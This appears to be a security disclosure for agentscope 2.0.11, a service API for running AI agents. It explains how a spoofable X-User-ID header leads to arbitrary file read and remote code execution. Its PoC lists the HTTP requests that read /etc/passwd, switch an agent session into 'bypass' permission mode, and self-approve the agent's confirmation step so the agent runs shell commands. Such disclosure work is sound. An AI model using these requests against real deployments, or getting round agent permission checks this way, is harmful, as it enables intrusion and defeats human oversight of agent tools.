target: https://pypi.org/project/agentscope/2.0.11/
version: 2.0.11
```
sha256: 9b602aebc76d349425193469f2c4dd413d2bff837a4d22b27cac57653349877a
```

agentscope 2.0.11 (the FastAPI service in `agentscope/app`) was discovered to contain an
authentication bypass that yields arbitrary file read and remote code execution. The service takes
the caller's identity from the `X-User-ID` request header, which the code itself documents as
"Temporary header-based identity" (`agentscope/app/deps.py:35-57`), so any client can claim any user.

1. `GET /workspace/files` streams any path: the handler only checks that a token or `X-User-ID` is
present (`_router/_workspace.py:563-577`) and the backend resolver, for absolute paths, just calls
`os.path.normpath` without checking workspace containment (`tool/_builtin/_backend.py:285-289`).
2. `PATCH /sessions/{session_id}?agent_id=` writes `permission_mode` (`_router/_session.py:536,542-544`),
   including `bypass`; the local workspace registers the `Bash` tool by default
   (`workspace/_local_workspace.py:141-143`), which runs `["/bin/sh","-c",command]`
   (`tool/_builtin/_bash.py:709-716`). A `UserConfirmResultEvent` can be supplied as the chat input,
   so the confirmation step is self-approved.

Affected code (tool/_builtin/_backend.py:285-289):

    target = os.path.normpath(path)   # absolute path escapes the workspace

POC:
```
POST /agent/     {"name":"a"}                                    -> 201 agent_id
POST /sessions/  {"agent_id":"<id>"}                             -> 201 session_id
GET  /workspace/files?agent_id=<id>&session_id=<sid>&path=/etc/passwd
                                                                 -> 200, full /etc/passwd

POST /credential/ {"data":{"type":"openai_credential","api_key":"x","base_url":"<llm>"}} -> 201
POST /sessions/   {"agent_id":"<id>","chat_model_config":{...}}  -> 201
PATCH /sessions/<sid>?agent_id=<id>  {"permission_mode":"bypass"} -> 200
POST /chat/       {"agent_id":"<id>","session_id":"<sid>","input":{"name":"user","role":"user",
                   "content":[{"type":"text","text":"run it"}]}}  -> 200
# -> command executed in the API process: uid=1000 ... (marker file written)
```

All 13 published `pip:agentscope` advisories affect versions <= 1.0.18; CVE-2026-6603 is code
injection inside a coding tool whose model must cooperate. This is an unauthenticated HTTP entry
point in the 2.x service API.
